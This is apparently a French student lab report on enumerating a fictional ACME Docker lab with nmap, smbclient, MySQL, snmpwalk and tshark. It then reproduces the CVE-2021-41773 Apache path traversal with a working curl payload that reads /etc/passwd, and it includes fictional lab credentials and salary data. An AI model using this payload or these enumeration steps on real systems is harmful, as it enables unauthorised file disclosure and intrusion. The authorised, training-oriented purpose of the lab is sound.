# TP2 — Fiche de surface d’attaque d’ACME

 **Nom / identifiant** :  Stéfan Troch 

 **Date** :  24 octobre 2026 

 **Position d’observation** :  Kali, hôte des deux réseaux Docker du laboratoire 

 **Périmètre de ces observations** :  `172.21.0.0/24` et `172.22.0.0/24` 




## Carte observée

Les sept cibles du laboratoire sont distinguées des passerelles `172.21.0.1` et `172.22.0.1`, qui sont des interfaces de Kali.

Les versions ci-dessous sont celles annoncées par les services ou relevées dans les notes. Une version annoncée ne constitue pas, à elle seule, une preuve de vulnérabilité.

| IP | Ports et protocoles testés | État observé | Services / versions identifiées | Limites / vérifications restantes |
|---|---|---|---|---|
| `172.21.0.10` | `80/tcp` ; scan des 1 000 ports TCP par défaut | `80/tcp open` | HTTP — Apache httpd **2.4.69** `((Unix))` | Les autres ports TCP et les ports UDP ne sont pas couverts par ce scan. |
| `172.21.0.11` | `22/tcp`, `80/tcp` ; scan des 1 000 ports TCP par défaut | `22/tcp open` ; `80/tcp closed` | SSH — OpenSSH **8.9p1 Ubuntu 3ubuntu0.18** ; protocole 2.0 | Aucun accès authentifié ni test de vulnérabilité démontré. |
| `172.21.0.13` | 1 000 ports TCP par défaut, puis `6379/tcp` ciblé | `6379/tcp open` ; aucun port ouvert dans le scan initial | Redis — **7.4.11** | Le scan ciblé révèle un service absent de la sélection initiale ; les autres ports restent à vérifier si nécessaire. |
| `172.21.0.14` | 1 000 ports TCP par défaut | Hôte actif ; les 1 000 ports TCP testés sont fermés | Aucun service identifié dans cette sélection | Les autres ports TCP et les ports UDP n’ont pas été exclus. Le rôle de cette cible reste inconnu. |
| `172.22.0.12` | `3306/tcp`, selon les notes | `open`, selon les notes | MySQL — **8.0.43**, selon les notes | Joindre une sortie ou une capture du scan LAN utilisant les bonnes adresses. |
| `172.22.0.13` | `139/tcp`, `445/tcp`, selon les notes | `open`, selon les notes | SMB — Samba smbd **4** ; version complète non identifiée | Le fonctionnement de SMB est confirmé en 2a ; joindre la sortie du scan pour les ports et la version. |
| `172.22.0.14` | `161/udp` ciblé | `161/udp open` | SNMP — agent identifié comme **SNMP Laboratories / pysnmp** ; SNMPv1 et SNMPv3 annoncés | Version logicielle exacte inconnue. Nmap mentionne `public` et le nom `enum-edge-router-01` ; les droits associés restent à examiner. |

> **Limite d’observation :** Kali accède directement aux deux segments Docker. Ces résultats décrivent l’accessibilité depuis Kali ; ils ne démontrent pas une exposition depuis Internet.

---

## Mission 1 — Cartographier et justifier ses observations

**Durée indicative :** 55 minutes.  
**Référence :** Borck, *week4 — Nmap Scanning & Scan Reporting*, parties 1, 2, 3, 5 et 7. Les adresses de l’énoncé du TP priment sur celles du guide.

### 1a — Qui répond ?

**Objectif :** repérer les hôtes actifs et distinguer les sept cibles des interfaces de Kali.

 Commande effectuée : `sudo nmap -sn 172.21.0.0/24`

<p align="center">
  <img src="https://github.com/user-attachments/assets/f0760c43-b816-4740-b686-2694ac579be8" alt="Découverte du réseau 172.21.0.0/24 : quatre cibles et la passerelle Kali répondent." width="576" />
</p>

*Capture 1 — Découverte des hôtes du réseau DMZ avec `sudo`.*

 Commande effectuée : `nmap -sn 172.21.0.0/24` & `nmap -sn 172.22.0.0/24`

<p align="center">
  <img src="https://github.com/user-attachments/assets/c88b393a-b4c4-40d8-bacc-89f8601c6979" alt="Découverte des deux réseaux Docker sans sudo : cinq adresses actives en DMZ et quatre en LAN, passerelles comprises." width="720" />
</p>

*Capture 2 — La capture montre les deux commandes sans `sudo`. La commande prévue dans le TP pour le LAN est `sudo nmap -sn 172.22.0.0/24`.*

| Réseau | Cibles ACME qui répondent | Interface de Kali | Total d’adresses actives |
|---|---|---|---|
| DMZ — `172.21.0.0/24` | `172.21.0.10`, `172.21.0.11`, `172.21.0.13`, `172.21.0.14` | `172.21.0.1` | **5**, dont **4 cibles** |
| LAN — `172.22.0.0/24` | `172.22.0.12`, `172.22.0.13`, `172.22.0.14` | `172.22.0.1` | **4**, dont **3 cibles** |

**Analyse :** les deux réseaux contiennent donc sept cibles actives observées. La découverte d’un hôte ne permet pas encore de connaître son rôle : les services détectés en 1b permettront de formuler une hypothèse.

| Élément | Explication |
|---|---|
| `nmap` | Envoie des sondes réseau et analyse les réponses pour découvrir des hôtes, ports et services. |
| `sudo` | Exécute la commande avec les privilèges administrateur sur Kali. Ce n’est pas une option de Nmap. | 
| `-sn` | Effectue la découverte des hôtes, sans lancer ensuite de scan des ports. |

### 1b — Quels ports, quels services ?

**Objectif :** identifier les ports accessibles et tenter d’identifier les services et leurs versions.

Commande effectuée : `nmap -sV -oN ~/tp2-traces/scan-dmz.txt 172.21.0.10,11,13,14`

<p align="center">
  <img src="https://github.com/user-attachments/assets/8a7e79c3-0f6d-4018-9bfb-b2450097ea40" alt="Scan de services de la DMZ : Apache sur le port 80, OpenSSH sur le port 22 et aucun port ouvert dans la sélection initiale pour les deux autres cibles." width="800" />
</p>

*Capture 3 — La commande visible comprend aussi `172.21.0.12`. Cette adresse ne fait pas partie des sept cibles indiquées dans l’énoncé ; la commande ci-dessus reprend les quatre cibles DMZ attendues.*

Commande effectuée : `nmap -sV -oN ~/tp2-traces/scan-lan.txt 172.22.0.12,13,14` (screenshot portant sur le .21)

<p align="center">
  <img src="https://github.com/user-attachments/assets/a3800d57-bd71-4586-be03-3b7cf4f76a13" alt="Ancien scan enregistré sous le nom scan-lan.txt mais visant des adresses 172.21.0.x : cette capture ne prouve pas le scan du LAN." width="800" />
</p>

**Comprendre les options :**

| Élément | Explication | Utilisation |
|---|---|---|
| `-sV` | Interroge les services pour tenter d’identifier leur protocole, leur logiciel et leur version. | `nmap -sV 172.22.0.12` |
| `-oN FICHIER` | Enregistre les résultats dans un fichier texte lisible. Ils restent aussi affichés dans le terminal. | `nmap -sV -oN ~/tp2-traces/scan-lan.txt 172.22.0.12,13,14` |
| `-p-` | Sélectionne tous les ports de 1 à 65 535 pour le protocole scanné ; TCP par défaut. | `nmap -p- 172.21.0.11` |
| `-p6379` | Sélectionne uniquement le port 6379. | `nmap -sV -p6379 172.21.0.13` |
| `-sU` | Effectue un scan des ports UDP. | `sudo nmap -sU -sV -p161 172.22.0.14` |

> **À retenir :** sans sélection particulière, Nmap teste les **1 000 ports TCP les plus courants**, et non les ports numérotés de 1 à 1 000. Un port supérieur à 1 000 peut donc appartenir à cette sélection. Un service absent du résultat peut aussi écouter sur un port qui n’a pas été testé.

**Exemple de commande pour élargir le scan TCP — résultat non joint :**

```bash
nmap -sV -p- -oN ~/tp2-traces/scan-complet.txt 172.21.0.13
```

**Vérification ciblée de Redis sur le port 6379 :**

Commande effectuee : `nmap -sV -p6379 -oN ~/tp2-traces/scan-redis.txt 172.21.0.13`

<p align="center">
  <img src="https://github.com/user-attachments/assets/dde74edd-a2b8-4a04-aa5e-18248b819b6c" alt="Scan ciblé de Redis : le port 6379/tcp est ouvert et la version annoncée est Redis 7.4.11." width="800" />
</p>

*Capture 5 — Redis 7.4.11 répond sur `6379/tcp`. La capture utilise le nom de fichier `redis.txt` ; la commande ci-dessus harmonise ce nom avec `scan-redis.txt`.*


Commande effectuee : `sudo nmap -sU -sV -p161 172.22.0.14`

<p align="center">
  <img src="https://github.com/user-attachments/assets/d2335a61-ec13-4348-8315-4fe5ef76a2a2" alt="Scan UDP : 161/udp est ouvert, SNMP répond et le nom enum-edge-router-01 est annoncé." width="800" />
</p>

*Capture 6 — Service SNMP accessible sur `161/udp` ; nom annoncé : `enum-edge-router-01`.*

**Hypothèses de rôle :** les services observés suggèrent un serveur web pour `172.21.0.10`, un service d’administration SSH pour `172.21.0.11`, une instance Redis pour `172.21.0.13`, une base MySQL pour `172.22.0.12` et un serveur de fichiers SMB pour `172.22.0.13`. Le nom `enum-edge-router-01` évoque un équipement réseau simulé pour `172.22.0.14`. Le rôle de `172.21.0.14` reste inconnu.

### 1c — Comparer deux façons de scanner

**Objectif :** comparer les méthodes SYN et TCP connect sur la même cible et les mêmes ports.


Commandes effectuees : `sudo nmap -sS -p22,80 172.21.0.11` & `nmap -sT -p22,80 172.21.0.11`

<p align="center">
  <img src="https://github.com/user-attachments/assets/8a1ca5f6-dc2a-4095-8f72-17f9db508faf" alt="Comparaison des scans SYN et TCP connect : les commandes correctement saisies indiquent 22/tcp ouvert et 80/tcp fermé." width="665" />
</p>

*Capture 7 — La commande intermédiaire contient `p22,80` sans tiret : Nmap le traite comme un nom de cible et lance le scan par défaut sur l’IP. La comparaison porte sur la première et la dernière commande, correctement saisies.*

| Option | Explication | Utilisation |
|---|---|---|
| `-sS` | Scan TCP SYN : sur un port ouvert, interrompt l’établissement avant le dernier ACK. Nécessite des privilèges adaptés. | `sudo nmap -sS -p22,80 172.21.0.11` |
| `-sT` | Scan TCP connect : établit complètement la connexion TCP, puis la ferme. Fonctionne sans privilèges particuliers. | `nmap -sT -p22,80 172.21.0.11` |

**Déroulement sur un port ouvert :**

| Étape | Scan SYN `-sS` | Scan TCP connect `-sT` |
|---|---|---|
| 1. Kali sollicite la cible | Envoi d’un **SYN** | Envoi d’un **SYN** |
| 2. La cible répond | Réception d’un **SYN/ACK** | Réception d’un **SYN/ACK** |
| 3. Kali réagit | Envoi d’un **RST** pour interrompre la tentative | Envoi d’un **ACK** : la connexion est établie |
| Ensuite | L’établissement reste incomplet | Nmap ferme rapidement la connexion |

**Réponses aux questions :**

- **Les ports trouvés changent-ils ?** Les deux scans donnent les mêmes résultats dans ce test : `22/tcp open` et `80/tcp closed`.
- **Lequel nécessite des privilèges ?** Le scan SYN utilise des privilèges permettant de fabriquer les paquets, obtenus ici avec `sudo`. Le scan TCP connect utilise les fonctions normales du système.
- **Qu’est-ce qui change dans l’établissement de la connexion ?** Le scan SYN interrompt la tentative avec un RST après le SYN/ACK. Le scan TCP connect termine l’établissement avec un ACK, puis ferme la connexion.
- **L’absence de logs applicatifs signifie-t-elle que le réseau n’a rien vu ?** Non. Les paquets peuvent être observés dans une capture ou par un pare-feu ou un IDS. Ces scans ne démontrent toutefois pas qu’une alerte a effectivement été déclenchée.

### 1d — Un script pour une question précise

**Objectif :** obtenir une information complémentaire avec NSE et préciser ce qu’elle permet de conclure.


Commandes effectuées : `nmap -sC 172.21.0.10,11` & `nmap -p6379 --script redis-info 172.21.0.13`

<p align="center">
  <img src="https://github.com/user-attachments/assets/36eee288-4510-46bc-9461-639c14d77d00" alt="Résultats NSE : méthode HTTP TRACE signalée, clés publiques SSH et informations Redis dont le rôle master." width="860" />
</p>

*Capture 8 — Résultats des scripts NSE par défaut, puis du script ciblé `redis-info`.*

| Élément | Explication | Utilisation |
|---|---|---|
| `-sC` | Exécute les scripts NSE de la sélection par défaut pour obtenir des informations complémentaires. | `nmap -sC 172.21.0.10,11` |
| `--script redis-info` | Exécute un script NSE ciblé qui demande des informations au service Redis. | `nmap -p6379 --script redis-info 172.21.0.13` |

**Information nouvelle retenue :** le script `redis-info` affiche `Role: master` pour `172.21.0.13`.

- **Utilité :** comprendre le rôle annoncé par cette instance dans une éventuelle organisation de réplication Redis.
- **Nature :** information de configuration. La version `7.4.11` est également affichée, mais elle était déjà connue grâce à `-sV`.
- **Limite :** ce résultat ne prouve ni un accès en écriture aux données, ni une prise de contrôle, ni une vulnérabilité exploitée.

Le script HTTP signale aussi `TRACE` parmi les méthodes potentiellement risquées. Cette indication décrit une configuration à examiner ; aucune exploitation de cette méthode n’est démontrée ici.

---

## Constats issus de la mission 1

### Constat 1 — Port TCP 22 accessible depuis Kali

- **Observation et preuve :** les commandes `sudo nmap -sS -p22,80 172.21.0.11` et `nmap -sT -p22,80 172.21.0.11` indiquent toutes deux `22/tcp open` et `80/tcp closed` — capture 7. Le scan `-sV` de la capture 3 annonce **OpenSSH 8.9p1 Ubuntu 3ubuntu0.18**.
- **Condition d’accès :** accès réseau depuis Kali au segment `172.21.0.0/24`, sans fournir d’identifiants applicatifs. Les privilèges obtenus avec `sudo` concernent uniquement Kali.
- **Risque / information réellement accessible :** un service SSH accepte des connexions TCP depuis ce point d’observation et révèle une version annoncée. Cela identifie une interface potentielle d’administration à examiner.
- **Ce que la preuve ne démontre pas :** aucune authentification réussie, aucun accès invité, aucun shell et aucune vulnérabilité ne sont démontrés. L’accessibilité depuis Internet n’a pas été testée.
- **Protection proposée et vérification attendue, y compris l’usage légitime :** si ce service sert à l’administration, réserver son accès aux postes d’administration autorisés par filtrage réseau. Vérifier qu’un poste non autorisé ne peut plus ouvrir la connexion, tout en conservant une connexion SSH fonctionnelle pour un administrateur légitime.

### Constat 2 — Service SNMP accessible sur UDP 161

- **Observation et preuve :** la commande `sudo nmap -sU -sV -p161 172.22.0.14` indique `161/udp open snmp` — capture 6. Nmap affiche également le nom annoncé `enum-edge-router-01`.
- **Condition d’accès :** sondes de détection envoyées depuis Kali sur le segment interne. Aucun compte utilisateur n’est fourni à la commande ; la sortie Nmap mentionne `public`. Les droits associés à cet accès restent à examiner.
- **Risque / information réellement accessible :** le service SNMP et un nom évoquant un équipement réseau sont identifiables. Ces renseignements facilitent la cartographie et orientent les vérifications suivantes.
- **Ce que la preuve ne démontre pas :** aucune modification de configuration, aucun accès administrateur et aucune vulnérabilité exploitable ne sont démontrés. Le nom annoncé ne suffit pas à déterminer le matériel réel.
- **Protection proposée et vérification attendue, y compris l’usage légitime :** limiter l’accès à UDP 161 aux serveurs de supervision autorisés. Vérifier que les requêtes d’un poste non autorisé sont bloquées, tandis que la supervision légitime continue de fonctionner.

---

## Mission 2 — Faire parler les services


### 2a — SMB : qu’est-ce qui change avec un compte ?

**Objectif :** comparer les informations accessibles sans identifiants personnels avec celles accessibles à l’aide du compte fourni dans le TP.

#### Découvrir les partages

 Commande effectuee : `smbclient -L //172.22.0.13 -U '%' -N`

<p align="center">
  <img src="https://github.com/user-attachments/assets/313fbf33-59b6-4c31-971e-d0c476224aa5" alt="Énumération SMB de public, staff et IPC$, suivie d’essais contenant des erreurs de syntaxe ou visant la passerelle 172.22.0.1." width="1000" />
</p>

*Capture 9 — La commande de liste visible comporte aussi `-c 'ls'`. La liste des partages est obtenue ; les essais suivants contiennent une syntaxe incomplète ou visent `172.22.0.1`, la passerelle Kali.*

| Partage | Type affiché | Interprétation |
|---|---|---|
| `public` | `Disk` | Partage de fichiers dont le contenu et les droits doivent être examinés. Son nom ne garantit pas que les données sont sans risque. |
| `staff` | `Disk` | Partage de fichiers destiné au personnel ; les droits d’accès sont à tester. |
| `IPC$` | `IPC` | Partage de communication entre processus, notamment utilisé pour des échanges et fonctions de gestion SMB. |

**Analyse :** l’énumération révèle les noms des partages. La lecture de leurs fichiers doit être vérifiée séparément.

L’erreur de reconnexion **SMB1** visible après la liste concerne la recherche de groupes de travail ; elle n’annule pas la liste de partages déjà obtenue.

#### Tester la lecture dans le partage public

Commande effectuee : `smbclient //172.22.0.13/public -U '%' -N -c 'ls; get policy.txt -'`

> Cette commande tente de lister les fichiers de `public`, puis de lire `policy.txt`. Le `-` final demande l’affichage du contenu dans le terminal.

**Résultat consigné dans les notes :** le partage `public` est lisible sans identifiants personnels. Le fichier `policy.txt` indique :

- que les sauvegardes sont effectuées chaque nuit ;
- qu’elles utilisent un compte de service nommé `adminservice` ;
- que le service NOC peut être contacté à l’adresse `noc@enum.lab` ;
- que le réseau interne est réservé aux usages professionnels autorisés.

Ces informations peuvent aider à comprendre l’organisation interne et à identifier un compte de service à examiner. Aucun mot de passe ni accès à un autre service n’est établi par cette lecture.

*Trace à ajouter : la sortie de la commande correcte sur `172.22.0.13/public`. Les essais visant `172.22.0.1` dans la capture 9 ne prouvent pas cette lecture.*

#### Tester staff sans compte personnel

Commande effectuee : `smbclient //172.22.0.13/staff -U '%' -N -c 'ls'`

**Résultat consigné dans les notes :** accès refusé au partage `staff` dans ces conditions.

```text
tree connect failed: NT_STATUS_ACCESS_DENIED
```
Ce refus concerne l’ouverture du partage. Il faut conserver la trace correspondant à la bonne cible `172.22.0.13`.

#### Comparer avec le compte fourni

Commande effectuee  : smbclient //172.22.0.13/staff -U 'jdoe%Summer2024!' -c 'ls; get staff_roster.txt -'`

<p align="center">
  <img src="https://github.com/user-attachments/assets/c6631acc-66ad-4a6b-a2e6-de3d25412109" alt="Lecture réussie de staff_roster.txt dans le partage staff avec le compte fourni jdoe : annuaire interne et notes sur les sauvegardes." width="800" />
</p>

*Capture 10 — La bonne cible `172.22.0.13` est utilisée. Le compte fourni `jdoe` permet de lister `staff` et de lire `staff_roster.txt`.*

**Informations supplémentaires obtenues :**

- un annuaire interne contenant des noms, identifiants, départements et adresses e-mail d’employés ;
- l’identification du compte `adminservice` comme compte de sauvegarde ;
- une note indiquant que le mot de passe de sauvegarde devrait être conservé dans le gestionnaire de mots de passe de l’équipe et ne devrait pas aussi se trouver dans la table MySQL `system_config`.

Cette note donne une piste à vérifier en 2b. La lecture de `staff_roster.txt` ne démontre pas encore la présence du mot de passe dans MySQL.

#### Comprendre les commandes SMB

| Élément | Explication | Utilisation |
|---|---|---|
| `smbclient` | Client permettant d’interroger un serveur SMB et d’accéder à ses partages. | `smbclient -L //172.22.0.13 -U '%' -N` |
| `-L` | Demande la liste des partages proposés par le serveur. | `smbclient -L //172.22.0.13 -U '%' -N` |
| `//SERVEUR/PARTAGE` | Désigne le serveur et le partage auquel se connecter. | `//172.22.0.13/public` |
| `-U '%'` | Fournit un nom d’utilisateur et un mot de passe vides ; le serveur décide de l’accès accordé. | `-U '%'` |
| `-U 'UTILISATEUR%MOT_DE_PASSE'` | Fournit les identifiants du compte à utiliser. | `-U 'jdoe%Summer2024!'` |
| `-N` | Supprime la demande de mot de passe ; cette option ne contourne pas les contrôles du serveur. | `-U '%' -N` |
| `-c '…'` | Exécute les commandes SMB indiquées, séparées par des points-virgules, puis quitte. | `-c 'ls; get policy.txt -'` |
| `ls` | Liste les fichiers du dossier distant courant. | `-c 'ls'` |
| `get FICHIER -` | Lit le fichier distant et envoie son contenu vers la sortie standard du terminal. | `get policy.txt -` |

#### Analyse de la différence d’accès

| Opération | Sans identifiants personnels | Avec le compte fourni `jdoe` | Preuve disponible dans ce document |
|---|---|---|---|
| Lister les partages | Réussi | Non comparé ici | Capture 9 |
| Lire `public/policy.txt` | Réussi selon les notes | Non comparé ici | Sortie ou capture correspondante à ajouter |
| Ouvrir `staff` et lister son contenu | Refusé selon les notes | Réussi | Capture 10 pour `jdoe` ; trace du refus en invité à ajouter |
| Lire `staff/staff_roster.txt` | Non démontré dans cet accès | Réussi | Capture 10 |

**Quel compte de service apparaît dans les documents ?** Le compte `adminservice`, associé aux sauvegardes.

**Un partage public est-il forcément un défaut ?** L’accès invité peut répondre à un besoin légitime. Le risque dépend des documents publiés, des droits accordés et des personnes pouvant atteindre le partage. Les informations internes doivent être évaluées avant publication.

**Ce que la comparaison montre :** l’authentification présente une identité au serveur ; les autorisations déterminent ensuite les partages et fichiers accessibles. Un accès réussi avec le compte fourni démontre les droits de ce compte. Il ne suffit pas à démontrer une vulnérabilité ou des droits administrateur.

### 2b — MySQL : inspection avec l’accès administrateur fourni


```bash
MySQL [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| employees          |
| information_schema |
| mysql              |
| performance_schema |
| sys                |
+--------------------+
```
```bash
MySQL [employees]> select * from employees;
+----+--------------+------------------------+------------+-------------------------------+-----------------------+------------+                    
| id | username     | full_name              | department | title                         | email                 | hire_date  |                    
+----+--------------+------------------------+------------+-------------------------------+-----------------------+------------+                    
|  1 | jdoe         | Jane Doe               | IT         | Network Engineer              | jdoe@enum.lab         | 2021-03-15 |
|  2 | asmith       | Alex Smith             | Support    | Helpdesk Technician           | asmith@enum.lab       | 2022-07-01 |
|  3 | adminservice | Backup Service Account | IT         | Automated Backup Account      | adminservice@enum.lab | 2020-01-10 |
|  4 | mharrison    | Marcus Harrison        | Executive  | Chief Information Sec Officer | mharrison@enum.lab    | 2018-11-05 |
|  5 | ckent        | Clark Kent             | Editorial  | Staff Writer                  | ckent@enum.lab        | 2023-02-14 |
+----+--------------+------------------------+------------+-------------------------------+-----------------------+------------+
5 rows in set (0.001 sec)
```
Quel secret technique est stocké de façon lisible ?

**Admin et pw du compte sauvegarde. pwd stocké en clair.**

```bash
MySQL [employees]> select * from system_config;
+----------------+------------------------+
| cfg_key        | cfg_value              |
+----------------+------------------------+
| admin_portal   | https://admin.enum.lab |
| backup_pw      | BaK-2024-c0ld!         |
| backup_user    | adminservice           |
| helpdesk_phone | +1-555-0144            |
| smtp_relay     | smtp.internal.enum.lab |
+----------------+------------------------+
```
Quelle donnée métier est sensible ?  
**la table des salaires **

```bash
MySQL [employees]> select * from salaries;
+----+-------------+---------------+--------------------------+--------------+
| id | employee_id | annual_salary | bank_account             | confidential |
+----+-------------+---------------+--------------------------+--------------+
|  1 |           1 |      98000.00 | GB29-NWBK-6016-1331-9268 |            1 |
|  2 |           2 |      54000.00 | GB29-NWBK-6016-1331-4421 |            1 |
|  3 |           3 |      61000.00 | GB29-NWBK-6016-1331-7788 |            1 |
|  4 |           4 |     240000.00 | GB29-NWBK-6016-1331-0001 |            1 |
|  5 |           5 |      47000.00 | GB29-NWBK-6016-1331-5590 |            1 |
+----+-------------+---------------+--------------------------+--------------+
```
Quel est le lien avec le compte mentionné dans SMB ?

**Dans le fichier `staff_roster.txt` du partage SMB `staff`, nous avions découvert que le compte `adminservice` était utilisé pour les sauvegardes nocturnes.**

**Le document précisait également que son mot de passe `BaK-2024-c0ld!` devait être conservé dans le gestionnaire de mots de passe de l'équipe et non dans la table `system_config`.**

Distinguez ce que vous avez prouvé et ce qui resterait à vérifier : vous n'avez pas testé ce secret sur un autre service.
**Ce qu'on a prouvé :**

- `Root` c'est fort. ça donne un acces partout (salaires, des données sensibles mal stockées)

**Ce qui est a faire :**

- tester le compte `adminservice ` et le pwd `BaK-2024-c0ld!`


### 2c. NMP : le profil d'un équipement

| Commande | Explication | Utilisation |
|---|---|---|

Commande effectuee : `snmpwalk -v2c -c public 172.22.0.14 1.3.6.1.2.1.1`

Information | Valeur |
| -- | -- |
| Modèle annoncé | Cisco ENUM-2901 |
| Version logicielle | Cisco IOS 15.7(3)M3 |
| Nom de l'équipement | enum-edge-router-01 |
| Contact | noc@enum.lab |
| Emplacement | HQ Datacenter - Rack 12 - Edge Rack |
| Uptime annoncé | 79 jours, 5 h 25 min |
| Community SNMP | public |


Quelle information aiderait à préparer une attaque ? 

 - Modele, version du device. On peut trouver des failles.
 - Son emplacement et le contact.
 -  

deux constats argumentés et le profil SNMP


| Titre | Observations |
| --- | --- |
| Observation et preuve (commande, fichier de sortie ou paquet) | `snmpwalk -v2c -c public 172.22.0.14 1.3.6.1.2.1.1` permet de lire le profil système présenté dans le tableau |
| Condition d'accès (invité, compte fourni, secret partagé, test de vulnérabilité) | Via Kali et via le secret partagé public |
| Risque / information réellement accessible | aucuns critique, présence d'informations sur le matériel & sur son empalcement. |
| Ce que la preuve ne démontre pas | La présence de failles ou de potentielles attaques réalisées. |
| Protection proposée et vérification attendue (y compris l'usage légitime) | Chiffrer, changer le protocole, restreindre acces |

| Titre | Observations |
| --- | --- |
| Observation et preuve (commande, fichier de sortie ou paquet) | l'acces a des données sensibles dans public policy |
| Condition d'accès (invité, compte fourni, secret partagé, test de vulnérabilité) | guest/ acces public |
| Risque / information réellement accessible | informations sensible sur des pratiques de l'entreprise |
| Ce que la preuve ne démontre pas |  |
| Protection proposée et vérification attendue (y compris l'usage légitime) | Déplacer ces infos dans des niveaux de sécurités supérieurs |

Quelles corrections apporter sans empêcher les accès légitimes ?


Deplacer les données sensibles de public vers staff par exemple.
Mettre a jour certains protocoles SNMTPv2 vers v3.
chiffrer les mots de passe et les stocker dans des endroits plus appropriés.

Recoupement des informations SMB et MySQL

On a pu observer une pratique en matiere de back up de l'entreprise et trouver le pwd et l'user qui en est responsable. Aucun faile pour le moment, mais c'est clairmenet un risque sur les protocoles et les templates que l'entreprise reproduit pe ailleurs ( le style du mdp etc).

### 2d — Capturer puis expliquer une trace (~25 min)
Commande effectuee : `ip -o -4 addr show`
| Adresse IP | interface |
| --- | --- |
| 172.22.0.1/24 | br-e2ad975197b2 |
| 172.22.0.1 | br-60b6b4b1e71e |

Commande effectuée : `sudo tshark -i br-60b6b4b1e71e -f 'net 172.22.0.0/24 and (tcp or udp port 161)' \
-a duration:30 -w /tmp/tp2-reseau.pcapng` & sur un autre shell `sudo nmap -sS -p445 172.22.0.13` `snmpwalk -v2c -c public 172.22.0.14 1.3.6.1.2.1.1`

<img width="1597" height="660" alt="image" src="https://github.com/user-attachments/assets/570f0dd0-6f9c-42ae-9669-1da5ec2ac4a4" />

**qui sollicite quel port ?** Kali via `445/tcp ` Il y a un echange 3way handshake
**qu'apprend un observateur qui n'a pas vu votre terminal ? ** On a les ports, protocoles et ip ainsi que la communauté public
**Un secret plus long suffirait-il à corriger l'absence de chiffrement ?** Le protocole n'est pas chiffré
**Avez-vous prouvé qu'un IDS a déclenché une alerte?** Non

| Titre | Observations |
| --- | --- |
| Observation et preuve  | community `public` est en clair |
| Condition d'accès  |  il faut avoir accès au PCAP ou pouvoir observer le trafic concerné |
| Risque / information réellement accessible | intercepter ce secret snmtp |
| Limite | La capture ne démontre ni des droits en écriture, ni une prise de contrôle |
| Protection proposée | snmtpv3 |


## Mission 3 : Une version, une CVE, une preuve

_Base : Vulhub — Apache HTTP Server CVE-2021-41773. Même cible et test de lecture de fichier que
dans le labo d'origine. Le test est guidé : vous devez expliquer ce qu'il démontre, pas inventer un
exploit._

### 1 Identifier : 
`Apache httpd 2.4.49 ` avec une faille : 
[CVE-2021-41773](https://www.cve.org/CVERecord?id=CVE-2021-41773) (critical): Path traversal and file disclosure vulnerability in Apache HTTP Server 2.4.49
### 2. COmparer : 

`curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8080/etc/passwd` => `404`

`curl -sS --path-as-is \
'http://127.0.0.1:8080/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd'`

```bash
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
```
### 3. Expliquer

On observe que nous pouvons lire des fichiers du contenair meme via une requete web. `etc/passwd`
`%2e` permet d'exploiter une faille de apache 2.49et n'est pas chiffré.

### 4. Conclure :

Cette faille donne acces a l'arborescence du contenair via l'utilisation `.%2e` et permet la lecture du fichier /etc/passwd. 
Mettre a jour Apache il faudra

```bash
└─$ docker-compose -f apache-cve/docker-compose.yml logs --tail=30 apache

acme-apache-cve  | AH00558: httpd: Could not reliably determine the server's fully qualified domain name, using 172.18.0.2. Set the 'ServerName' directive globally to suppress this message
acme-apache-cve  | AH00558: httpd: Could not reliably determine the server's fully qualified domain name, using 172.18.0.2. Set the 'ServerName' directive globally to suppress this message
acme-apache-cve  | [Mon Oct 26 14:11:20.653018 2026] [mpm_event:notice] [pid 1:tid 140392381908096] AH00489: Apache/2.4.49 (Unix) configured -- resuming normal operations
acme-apache-cve  | [Mon Oct 26 14:11:20.654382 2026] [core:notice] [pid 1:tid 140392381908096] AH00094: Command line: 'httpd -D FOREGROUND'
acme-apache-cve  | 172.18.0.1 - - [26/Oct/2026:14:16:56 +0000] "GET /etc/passwd HTTP/1.1" 404 196
acme-apache-cve  | 172.18.0.1 - - [26/Oct/2026:14:17:48 +0000] "GET /icons/.%2E/.%2E/.%2E/.%2E/etc/passwd HTTP/1.1" 200 926
                                                                                                                             

```
## Mission 4 — Extension : d'un vieux service à un shell


# TP2 — Fiche de révision

> **Objectif :** savoir expliquer un cas fourni à partir d’une commande, d’une sortie ou d’une capture : ce qui a été fait, ce que cela prouve, ses limites et la protection adaptée.

## 1. Distinguer actif et passif, puis situer l’observation

Une action **active** envoie des requêtes à la cible : Nmap, `snmpwalk` ou une connexion SMB. Même une simple demande de lecture est active.

Une observation **passive** examine du trafic existant, par exemple la lecture d’un PCAP dans Wireshark.

Dans le TP, Kali accède directement aux deux réseaux Docker autorisés : `172.21.0.0/24` et `172.22.0.0/24`. Le serveur Apache de la mission 3 est autorisé sur `127.0.0.1:8080` ; l’extension optionnelle vise son conteneur local dédié.

Un service accessible depuis Kali n’est pas forcément accessible depuis Internet. Les adresses `.1` des deux réseaux Docker appartiennent à Kali.

**À savoir expliquer :** la méthode utilisée, le périmètre autorisé et l’influence du point d’observation sur les résultats.

## 2. Expliquer les différents niveaux de découverte

| Niveau | Ce qu’il cherche à établir |
|---|---|
| **Découverte d’hôtes** | Quelles machines répondent aux sondes utilisées ? |
| **Scan de ports** | Quels ports TCP ou UDP répondent, et dans quel état ? |
| **Identification de service** | Quel service ou logiciel répond ? |
| **Identification de version** | Quelle version le service annonce-t-il ou laisse-t-il identifier ? |

